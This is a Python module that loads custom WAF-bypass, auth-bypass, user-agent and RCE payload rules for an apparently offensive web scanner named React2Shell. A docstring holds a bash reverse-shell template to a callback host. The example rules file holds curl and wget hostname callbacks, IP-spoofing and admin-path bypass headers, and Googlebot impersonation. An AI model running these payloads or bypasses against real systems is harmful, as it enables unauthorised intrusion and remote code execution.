"""
Custom Bypass Rules Loader for React2Shell Scanner.

Allows users to define custom WAF/auth bypass rules in YAML or JSON format.
Rules are loaded at scan time and merged with built-in bypasses.
"""

import os
import json
from typing import Optional, Dict, List, Any
from pathlib import Path

# Try to import yaml, fallback to JSON-only if not available
try:
    import yaml
    YAML_AVAILABLE = True
except ImportError:
    YAML_AVAILABLE = False


class CustomRulesLoader:
    """
    Loads and manages custom bypass rules from YAML/JSON files.

    Supported rule types:
    - waf_bypasses: Custom WAF bypass headers/techniques
    - auth_bypasses: Custom auth bypass headers/paths
    - user_agents: Custom User-Agent strings
    - payloads: Custom RCE payload templates
    """

    DEFAULT_RULES_DIR = ".react2shell"
    DEFAULT_RULES_FILE = "custom_rules.yaml"

    def __init__(
        self,
        rules_file: Optional[str] = None,
        rules_dir: Optional[str] = None,
        verbose: bool = False
    ):
        """
        Initialize custom rules loader.

        Args:
            rules_file: Path to rules file (YAML or JSON)
            rules_dir: Directory to search for rules files
            verbose: Enable verbose output
        """
        self.verbose = verbose
        self.rules: Dict[str, Any] = {
            'waf_bypasses': [],
            'auth_bypasses': [],
            'user_agents': [],
            'payloads': [],
            'headers': {},
        }
        self.loaded_from: Optional[str] = None

        # Try to load rules
        if rules_file:
            self._load_file(rules_file)
        elif rules_dir:
            self._load_from_dir(rules_dir)
        else:
            # Try default locations
            self._load_default()

    def _load_file(self, filepath: str) -> bool:
        """Load rules from a specific file."""
        if not os.path.exists(filepath):
            if self.verbose:
                print(f"[RULES] File not found: {filepath}")
            return False

        try:
            with open(filepath, 'r', encoding='utf-8') as f:
                content = f.read()

            # Determine format and parse
            if filepath.endswith(('.yaml', '.yml')):
                if not YAML_AVAILABLE:
                    print(f"[RULES] YAML support not available. Install: pip install pyyaml")
                    return False
                data = yaml.safe_load(content)
            else:
                data = json.loads(content)

            if data:
                self._merge_rules(data)
                self.loaded_from = filepath
                if self.verbose:
                    print(f"[RULES] Loaded custom rules from: {filepath}")
                return True

        except Exception as e:
            if self.verbose:
                print(f"[RULES] Error loading {filepath}: {str(e)[:100]}")
        return False

    def _load_from_dir(self, directory: str) -> bool:
        """Load rules from a directory (searches for common filenames)."""
        filenames = [
            'custom_rules.yaml',
            'custom_rules.yml',
            'custom_rules.json',
            'rules.yaml',
            'rules.yml',
            'rules.json',
            'bypasses.yaml',
            'bypasses.json',
        ]

        for filename in filenames:
            filepath = os.path.join(directory, filename)
            if os.path.exists(filepath):
                return self._load_file(filepath)

        return False

    def _load_default(self) -> bool:
        """Load rules from default locations."""
        # Check current directory
        if self._load_from_dir('.'):
            return True

        # Check .react2shell directory in current directory
        if self._load_from_dir(self.DEFAULT_RULES_DIR):
            return True

        # Check home directory
        home_rules_dir = os.path.join(str(Path.home()), self.DEFAULT_RULES_DIR)
        if self._load_from_dir(home_rules_dir):
            return True

        return False

    def _merge_rules(self, data: Dict[str, Any]):
        """Merge loaded rules with existing rules."""
        # WAF bypasses
        if 'waf_bypasses' in data and isinstance(data['waf_bypasses'], list):
            self.rules['waf_bypasses'].extend(data['waf_bypasses'])

        # Auth bypasses
        if 'auth_bypasses' in data and isinstance(data['auth_bypasses'], list):
            self.rules['auth_bypasses'].extend(data['auth_bypasses'])

        # User agents
        if 'user_agents' in data and isinstance(data['user_agents'], list):
            self.rules['user_agents'].extend(data['user_agents'])

        # Payloads
        if 'payloads' in data and isinstance(data['payloads'], list):
            self.rules['payloads'].extend(data['payloads'])

        # Global headers
        if 'headers' in data and isinstance(data['headers'], dict):
            self.rules['headers'].update(data['headers'])

    def get_waf_bypasses(self) -> List[Dict[str, Any]]:
        """
        Get custom WAF bypass rules.

        Returns:
            List of WAF bypass configurations:
            [
                {
                    "name": "custom_cloudflare",
                    "waf_types": ["cloudflare"],
                    "headers": {"CF-Connecting-IP": "127.0.0.1"},
                    "priority": 10
                },
                ...
            ]
        """
        return self.rules.get('waf_bypasses', [])

    def get_auth_bypasses(self) -> List[Dict[str, Any]]:
        """
        Get custom auth bypass rules.

        Returns:
            List of auth bypass configurations:
            [
                {
                    "name": "custom_admin",
                    "headers": {"X-Original-URL": "/admin"},
                    "path_suffix": ";.js",
                    "priority": 10
                },
                ...
            ]
        """
        return self.rules.get('auth_bypasses', [])

    def get_user_agents(self) -> List[str]:
        """Get custom User-Agent strings."""
        return self.rules.get('user_agents', [])

    def get_payloads(self) -> List[Dict[str, Any]]:
        """
        Get custom RCE payload templates.

        Returns:
            List of payload configurations:
            [
                {
                    "name": "custom_reverse_shell",
                    "os": "linux",
                    "payload": "bash -i >& /dev/tcp/{callback_host}/{callback_port} 0>&1",
                    "encode": "base64"
                },
                ...
            ]
        """
        return self.rules.get('payloads', [])

    def get_headers(self) -> Dict[str, str]:
        """Get global custom headers to include in all requests."""
        return self.rules.get('headers', {})

    def has_rules(self) -> bool:
        """Check if any custom rules were loaded."""
        return any([
            self.rules.get('waf_bypasses'),
            self.rules.get('auth_bypasses'),
            self.rules.get('user_agents'),
            self.rules.get('payloads'),
            self.rules.get('headers'),
        ])

    def get_stats(self) -> Dict[str, Any]:
        """Get statistics about loaded rules."""
        return {
            'loaded_from': self.loaded_from,
            'waf_bypasses': len(self.rules.get('waf_bypasses', [])),
            'auth_bypasses': len(self.rules.get('auth_bypasses', [])),
            'user_agents': len(self.rules.get('user_agents', [])),
            'payloads': len(self.rules.get('payloads', [])),
            'headers': len(self.rules.get('headers', {})),
        }


def create_example_rules_file(output_path: str = 'custom_rules.yaml') -> str:
    """
    Create an example rules file for users to customize.

    Args:
        output_path: Path to write the example file

    Returns:
        Path to created file
    """
    example_rules = """# React2Shell Custom Bypass Rules
# Place this file in:
#   - Current directory
#   - .react2shell/ directory
#   - ~/.react2shell/
# Or specify with --rules-file

# Custom WAF bypass techniques
waf_bypasses:
  - name: "custom_cloudflare_bypass"
    waf_types: ["cloudflare"]  # Apply to these WAF types (or "all")
    headers:
      CF-Connecting-IP: "127.0.0.1"
      X-Forwarded-For: "127.0.0.1"
    priority: 10  # Higher = tried first

  - name: "custom_akamai_bypass"
    waf_types: ["akamai"]
    headers:
      True-Client-IP: "127.0.0.1"
      X-Real-IP: "127.0.0.1"
    priority: 10

# Custom auth bypass techniques
auth_bypasses:
  - name: "admin_path_bypass"
    headers:
      X-Original-URL: "/admin"
      X-Rewrite-URL: "/admin"
    priority: 10

  - name: "extension_bypass"
    path_suffix: ";.js"
    priority: 8

  - name: "double_url_encode"
    path_prefix: "/%2e%2e/"
    priority: 7

# Custom User-Agent strings (added to rotation)
user_agents:
  - "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
  - "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)"
  - "CustomSecurityScanner/1.0"

# Custom RCE payload templates
payloads:
  - name: "custom_curl"
    os: "linux"
    payload: "curl {callback_url}?h=$(hostname)"
    description: "Simple curl callback with hostname"

  - name: "custom_wget"
    os: "linux"
    payload: "wget -q -O- {callback_url}?h=$(hostname)"
    description: "Wget callback"

# Global headers (added to ALL requests)
headers:
  X-Bug-Bounty: "researcher@example.com"
  X-Security-Research: "true"
"""

    with open(output_path, 'w', encoding='utf-8') as f:
        f.write(example_rules)

    return output_path
